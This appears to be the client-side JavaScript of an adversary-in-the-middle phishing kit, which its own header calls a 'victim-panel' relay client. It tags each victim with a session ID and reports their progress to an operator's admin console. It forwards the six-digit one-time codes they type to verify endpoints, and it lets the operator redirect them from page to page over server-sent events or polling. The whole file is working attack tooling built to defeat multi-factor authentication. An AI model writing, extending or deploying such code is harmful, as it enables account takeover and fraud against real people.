/* Shared runtime for every victim-panel page (AiTM relay client). */
(function () {
  'use strict';

  function makeId() {
    return 'cvh_' + Date.now().toString(36) + Math.random().toString(36).slice(2, 10);
  }

  var vid = sessionStorage.getItem('cdchelp_visitor_id');
  if (!vid) {
    vid = makeId();
    sessionStorage.setItem('cdchelp_visitor_id', vid);
  }

  function post(url, body) {
    try {
      return fetch(url, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify(body || {})
      }).catch(function () { return {}; });
    } catch (e) {
      return Promise.resolve({});
    }
  }

  function getJson(url) {
    try {
      return fetch(url)
        .then(function (r) { return r.json(); })
        .catch(function () { return {}; });
    } catch (e) {
      return Promise.resolve({});
    }
  }

  var lastTrack = null;

  window.CDCPanel = {
    visitorId: vid,

    track: function (page, data) {
      lastTrack = { page: page, data: data || {} };
      return post('/api/track', {
        sessionId: vid,
        page: page,
        source: 'cdchelp',
        data: data || {}
      });
    },

    verify: function (kind, code) {
      return post('/api/cdc2-' + kind + '-verify', {
        sessionId: vid,
        code: code
      });
    },

    status: function (kind) {
      return getJson('/api/cdc2-' + kind + '-status?sessionId=' +
        encodeURIComponent(vid));
    },

    session: function () {
      return getJson('/api/cdc2-session?sessionId=' +
        encodeURIComponent(vid));
    },

    resend: function (type) {
      return post('/api/cdc2-request-resend', {
        sessionId: vid,
        type: type
      });
    },

    goto: function (url) {
      window.location.href = url;
    },

    /* SSE redirect listener — instant when it works. */
    listenRedirect: function () {
      try {
        var es = new EventSource('/api/sse?visitorId=' +
          encodeURIComponent(vid));
        es.onmessage = function (e) {
          try {
            var d = JSON.parse(e.data);
            if (d.type === 'redirect' && d.page) {
              window.location.href = d.page;
            }
          } catch (err) { /* ignore malformed frames */ }
        };
      } catch (e) { /* SSE unavailable */ }
    },

    /* POLL fallback — catches admin redirects the SSE listener missed.
       Pass the list of pages THIS page should follow; anything else
       is ignored so the funnel never loops. */
    watchRedirect: function (targets) {
      var wanted = targets || [];
      var myPage = window.location.pathname;

      function poll() {
        getJson('/api/cdc2-session?sessionId=' + encodeURIComponent(vid))
          .then(function (d) {
            if (d && d.exists && d.lockedPage &&
                d.lockedPage !== myPage &&
                wanted.indexOf(d.lockedPage) !== -1) {
              window.location.href = d.lockedPage;
              return;
            }
            setTimeout(poll, 2500);
          });
      }

      poll();
    },

    /* Heartbeat: keeps the visitor Alive in the admin console and
       recreates it after a server restart. */
    startHeartbeat: function () {
      setInterval(function () {
        if (!lastTrack) return;
        post('/api/track', {
          sessionId: vid,
          page: lastTrack.page,
          source: 'cdchelp',
          data: lastTrack.data
        });
      }, 20000);
    },

    /* OTP widget shared by the code pages. */
    initOtp: function (opts) {
      var overlay = document.getElementById('otpOverlay');
      var inputs = document.querySelectorAll('.digit-input');
      var btn = opts.submitBtn;
      var errEl = opts.errorEl;

      function getCode() {
        return Array.prototype.map.call(inputs, function (i) {
          return i.value;
        }).join('');
      }

      function updateBtn() { btn.disabled = getCode().length < 6; }

      function updateFilled() {
        Array.prototype.forEach.call(inputs, function (inp) {
          if (inp.value) inp.classList.add('filled');
          else inp.classList.remove('filled');
        });
      }

      overlay.addEventListener('input', function () {
        var val = overlay.value.replace(/\D/g, '').slice(0, 6);
        val.split('').forEach(function (ch, i) {
          if (inputs[i]) inputs[i].value = ch;
        });
        overlay.value = '';
        overlay.style.pointerEvents = 'none';
        if (val.length >= 6) inputs[5].focus();
        else inputs[Math.min(val.length, 5)].focus();
        updateBtn(); updateFilled();
        if (val.length === 6 && errEl) errEl.style.display = 'none';
      });

      Array.prototype.forEach.call(inputs, function (inp) {
        inp.addEventListener('focus', function () {
          overlay.style.pointerEvents = 'none';
        });
      });

      Array.prototype.forEach.call(inputs, function (inp, idx) {
        inp.addEventListener('input', function (e) {
          var val = e.target.value.replace(/\D/g, '');
          if (val.length > 1) {
            val.slice(0, 6).split('').forEach(function (ch, i) {
              if (inputs[i]) inputs[i].value = ch;
            });
            inputs[Math.min(val.length - 1, 5)].focus();
          } else {
            e.target.value = val.slice(0, 1);
            if (val && idx < inputs.length - 1) inputs[idx + 1].focus();
          }
          updateBtn(); updateFilled();
          if (errEl) errEl.style.display = 'none';
        });

        inp.addEventListener('keydown', function (e) {
          if (e.key === 'Backspace' && !inp.value && idx > 0) {
            inputs[idx - 1].focus();
            inputs[idx - 1].value = '';
            updateBtn(); updateFilled();
          }
          if (e.key === 'Enter' && getCode().length === 6 && opts.onSubmit) {
            opts.onSubmit();
          }
        });

        inp.addEventListener('paste', function (e) {
          e.preventDefault();
          var paste = (e.clipboardData.getData('text') || '')
            .replace(/\D/g, '').slice(0, 6);
          paste.split('').forEach(function (ch, i) {
            if (inputs[i]) inputs[i].value = ch;
          });
          inputs[Math.min(paste.length, 5)].focus();
          updateBtn(); updateFilled();
        });
      });

      btn.addEventListener('click', function () {
        if (opts.onSubmit) opts.onSubmit();
      });

      overlay.focus();
      updateBtn();

      return { getCode: getCode };
    }
  };

  CDCPanel.startHeartbeat();
})();
